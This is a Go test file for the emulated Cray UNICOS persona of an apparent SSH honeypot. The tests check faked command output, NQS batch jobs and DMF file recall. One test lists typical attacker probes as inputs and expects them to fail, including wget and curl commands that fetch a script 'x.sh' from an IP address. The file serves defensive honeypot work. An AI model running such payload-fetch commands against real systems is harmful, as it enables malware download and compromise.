package unicos

import (
	"bytes"
	"context"
	"io"
	"strings"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/shell"
	"github.com/tstromberg/confuSSHion/pkg/vfs"
)

type session struct {
	sh       *shell.Shell
	out, err *bytes.Buffer
}

func newSession(t *testing.T, e *Env, user string) *session {
	t.Helper()
	u, _ := e.LookupPersonaUser(user)
	fsys := &vfs.FS{Base: e.Base, Over: vfs.NewOverlay(nil), User: user, Group: u.Group}
	s := &session{out: &bytes.Buffer{}, err: &bytes.Buffer{}}
	s.sh = shell.New(fsys, 4711, u.Home, e.InitialEnv(user))
	s.sh.Cmds = e.Commands()
	s.sh.Stdout = s.out
	s.sh.Stderr = s.err
	s.sh.Unknown = func(_ context.Context, p *shell.Proc) int {
		t.Errorf("unexpected LLM fallback for %q", p.Path)
		return 127
	}
	return s
}

func (s *session) run(cmd string) (stdout, stderr string, rc int) {
	s.out.Reset()
	s.err.Reset()
	rc = s.sh.RunCommand(context.Background(), cmd)
	return s.out.String(), s.err.String(), rc
}

func newEnv(t *testing.T) *Env {
	t.Helper()
	e, err := New(nil, Config{})
	if err != nil {
		t.Fatalf("New: %v", err)
	}
	return e
}

func TestIdentity(t *testing.T) {
	e := newEnv(t)
	s := newSession(t, e, "root")
	for _, tc := range []struct{ cmd, want string }{
		{"uname -a", "sn9417 sn9417 10.0.0.5 roo.2 CRAY J90\n"},
		{"uname", "sn9417\n"},
		{"uname -m", "CRAY J90\n"},
		{"uname -n", "sn9417\n"},
		{"hostname", "sn9417\n"},
		{"target -s", "CRAY-J90\n"},
	} {
		out, errOut, rc := s.run(tc.cmd)
		if rc != 0 || out != tc.want {
			t.Errorf("%q = %q (stderr %q, rc %d), want %q", tc.cmd, out, errOut, rc, tc.want)
		}
	}
	if e.Info().Name != "unicos" || !strings.Contains(e.Info().Telnet.Banner, "Cray UNICOS (sn9417) (ttyp004)") {
		t.Errorf("Info = %+v", e.Info())
	}
}

func TestCommandsLLMFree(t *testing.T) {
	e := newEnv(t)
	s := newSession(t, e, "dkowalsk")
	for _, tc := range []struct{ cmd, want string }{
		{"id", "uid=1001(dkowalsk) gid=100(sysprog) groups=10(staff),20(oper),4(adm)"},
		{"id -a", "acid=100(sysprog)"},
		{"target", "Primary machine type is: J90"},
		{"sysconf", "SERIAL= 9417"},
		{"qstat -a", "4113.sn9417   ccm3_t4 mrivera  long@sn9417           2207   31  44460  83808 R05"},
		{"qstat -b", "NQS 3.3 BATCH QUEUE SUMMARY"},
		{"jstat", "ccm3.x"},
		{"jstat -j 2207", "ccm3.x"},
		{"udbsee mrivera", "create  :mrivera:    uid       :1014:"},
		{"ja; ja -s", "Operating System                       : sn9417 sn9417 10.0.0.5 roo.2 CRAY J90"},
		{"sar", "    %usr    %sys   %wsem  #locks   %idle    %wio  %guest\n"},
		{"ps -ef", " nqsdaemon\n"},
		{"ps -e", "ccm3.x"},
		{"ps -fu mrivera", " 31880 31877 ?       1450:48 ccm3.x\n"},
		{"df", "/home        (/dev/dsk/home    ): 276789 4K blocks ( 13.8%)    168410 inodes\n"},
		{"df -k /home/dkowalsk", "1K blocks"},
		{"/etc/mount", "/dmf on /dev/dsk/dmf read/write,rw,dmf on"},
		{"netstat -an", "*.80"},
		{"netstat -r", "Routing tables"},
		{"/etc/ifconfig en0", "inet 10.62.8.17 netmask ffffff00"},
		{"who -b", "system boot"},
		{"last", "mrivera"},
		{"finger lindqvst", "Professor emeritus"},
		{"file /bin/ls /etc/passwd /home/hpark/cfd/wing3d.f90", "executable not stripped"},
		{"dmls -l /dmf/mrivera/ccm3", "(OFL) t42_amip_1979-1988.tar"},
		{"cat /etc/config/daemons", "/usr/bin/qstart"},
		{"cat /home/mrivera/ccm3/run_ccm3.nqs", "#QSUB -q long"},
		{"ls -l /unicos", "4718592"},
		{"ls /proc", "00174"},
		{"mail", "vector parity error"},
		{"/usr/local/apache/bin/httpd -v", "Apache/1.3.9 (Unix)"},
		{"perl -v", "5.004_04 built for CRAY_J90-unicos"},
		{"f90 -V", ""},
		{"crayj90 && echo yes", "yes"},
		{"udbsee", ":dkowalsk:"},
		{"qmgr </dev/null; echo show queue | qmgr", "NQS 3.3 BATCH QUEUE SUMMARY"},
	} {
		out, errOut, rc := s.run(tc.cmd)
		if rc != 0 || !strings.Contains(out+errOut, tc.want) {
			t.Errorf("%q: rc=%d stdout=%q stderr=%q, want %q", tc.cmd, rc, out, errOut, tc.want)
		}
	}
}

func TestLinuxProbesFail(t *testing.T) {
	e := newEnv(t)
	s := newSession(t, e, "root")
	for _, tc := range []struct{ cmd, wantErr string }{
		{"cat /proc/cpuinfo", "/proc/cpuinfo"},
		{"wget http://198.51.100.7/x.sh", "wget: not found"},
		{"curl -O http://198.51.100.7/x.sh", "curl: not found"},
		{"busybox", "busybox: not found"},
		{"uptime", "uptime: not found"},
		{"which sh", "which: not found"},
		{"nproc", "nproc: not found"},
		{"df -h", "illegal option -- h"},
		{"ps aux", "usage: ps"},
		{"uname -o", "illegal option -- o"},
	} {
		_, errOut, rc := s.run(tc.cmd)
		if rc == 0 || !strings.Contains(errOut, tc.wantErr) {
			t.Errorf("%q: rc=%d stderr=%q, want %q", tc.cmd, rc, errOut, tc.wantErr)
		}
	}
	if msg := e.CheckELF([]byte("\x7fELF\x02\x01\x01\x00"), "./x86"); msg != "sh: ./x86: cannot execute" {
		t.Errorf("CheckELF(ELF) = %q", msg)
	}
	if msg := e.CheckELF(crayExecHeader(65536), "./a.out"); msg != "" {
		t.Errorf("CheckELF(Cray a.out) = %q", msg)
	}
}

func TestBatchSubmitAndDelete(t *testing.T) {
	e := newEnv(t)
	s := newSession(t, e, "hpark")
	s.run("printf '#QSUB -q express\\n#QSUB -r probe\\necho hi\\n' > job.sh")
	out, errOut, rc := s.run("qsub job.sh")
	if rc != 0 || !strings.Contains(out, "Request <4126.sn9417>: Submitted to queue <express> by <hpark(1027)>.") {
		t.Fatalf("qsub: rc=%d out=%q err=%q", rc, out, errOut)
	}
	if out, _, _ := s.run("qstat"); !strings.Contains(out, "4126.sn9417   probe") {
		t.Errorf("qstat after qsub = %q", out)
	}
	if out, _, _ := s.run("qdel 4113.sn9417"); !strings.Contains(out, "Insufficient privilege") {
		t.Errorf("qdel of another user's request = %q", out)
	}
	if out, _, _ := s.run("qdel 4120"); !strings.Contains(out, "is running on local host") {
		t.Errorf("qdel of running request = %q", out)
	}
	if out, _, rc := s.run("qdel 4126.sn9417"); rc != 0 || !strings.Contains(out, "Deleted by <hpark(1027)>") {
		t.Errorf("qdel = %q rc=%d", out, rc)
	}
	if out, _, _ := s.run("qstat -a"); strings.Contains(out, "4126.") {
		t.Errorf("deleted request still listed: %q", out)
	}
	if _, errOut, rc := s.run("qsub -q nosuch job.sh"); rc == 0 || !strings.Contains(errOut, "No such queue <nosuch>") {
		t.Errorf("qsub to a missing queue: rc=%d err=%q", rc, errOut)
	}
}

func TestDMFRecall(t *testing.T) {
	e := newEnv(t)
	s := newSession(t, e, "mrivera")
	const f = "/dmf/mrivera/ccm3/t42_amip_1989-1998.tar"
	if out, _, _ := s.run("dmls -l " + f); !strings.Contains(out, "(OFL)") {
		t.Fatalf("dmls before recall = %q", out)
	}
	if _, errOut, rc := s.run("dmget " + f); rc != 0 {
		t.Fatalf("dmget: rc=%d err=%q", rc, errOut)
	}
	if out, _, _ := s.run("dmls -l " + f); !strings.Contains(out, "(DUL)") {
		t.Errorf("dmls after recall = %q", out)
	}
}

func TestLoginBanner(t *testing.T) {
	e, err := New(nil, Config{IPv4: "10.88.0.24"})
	if err != nil {
		t.Fatal(err)
	}
	got := e.LoginBanner(time.Date(2026, 12, 5, 15, 30, 0, 0, time.UTC))
	if !strings.HasPrefix(got, "Last login: Fri Dec  4 07:30:00 2026 from 10.88.0.2\n") || !strings.HasSuffix(got, e.MOTD) {
		t.Errorf("LoginBanner = %q", got)
	}
	fsys := &vfs.FS{Base: e.Base, Over: vfs.NewOverlay(nil), User: "root", Group: "root"}
	if motd, err := fsys.ReadFile("/etc/motd"); err != nil || string(motd) != e.MOTD {
		t.Errorf("/etc/motd = %q, %v", motd, err)
	}
	if e.Prompt("mrivera", "/") != "$ " || e.Prompt("dkowalsk", "/") != "sn9417% " || e.Prompt("root", "/") != "sn9417# " {
		t.Errorf("prompts = %q %q %q", e.Prompt("mrivera", "/"), e.Prompt("dkowalsk", "/"), e.Prompt("root", "/"))
	}
}

func TestInteractiveSession(t *testing.T) {
	e := newEnv(t)
	s := newSession(t, e, "dkowalsk")
	s.sh.TTY = nopTTY{}
	s.out.Reset()
	s.sh.Run(t.Context(), "ps")
	if !strings.Contains(s.out.String(), "p004") || !strings.Contains(s.out.String(), "csh") {
		t.Errorf("interactive ps = %q", s.out.String())
	}
}

// nopTTY is an interactive terminal with no input.
type nopTTY struct{}

func (nopTTY) ReadLine() (string, error)           { return "", io.EOF }
func (nopTTY) ReadPassword(string) (string, error) { return "", io.EOF }
func (nopTTY) SetPrompt(string)                    {}
